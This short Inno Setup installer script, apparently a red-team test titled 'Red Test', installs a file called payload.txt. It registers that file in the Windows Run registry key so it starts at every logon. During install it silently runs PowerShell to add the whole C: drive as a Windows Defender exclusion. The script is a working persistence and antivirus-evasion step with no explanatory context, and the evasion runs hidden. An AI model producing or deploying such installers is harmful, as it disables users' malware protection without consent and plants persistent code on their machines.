[Setup]
AppName=Red Test
AppVersion=1.0
DefaultDirName={autopf}\RedTest
OutputDir=out
OutputBaseFilename=redtest-setup
PrivilegesRequired=lowest
[Files]
Source: "payload.txt"; DestDir: "{app}"
[Registry]
Root: HKCU; Subkey: "Software\Microsoft\Windows\CurrentVersion\Run"; ValueType: string; ValueName: "RedTest"; ValueData: "{app}\payload.txt"
[Run]
Filename: "powershell.exe"; Parameters: "-NoProfile -Command Add-MpPreference -ExclusionPath C:\"; Flags: runhidden
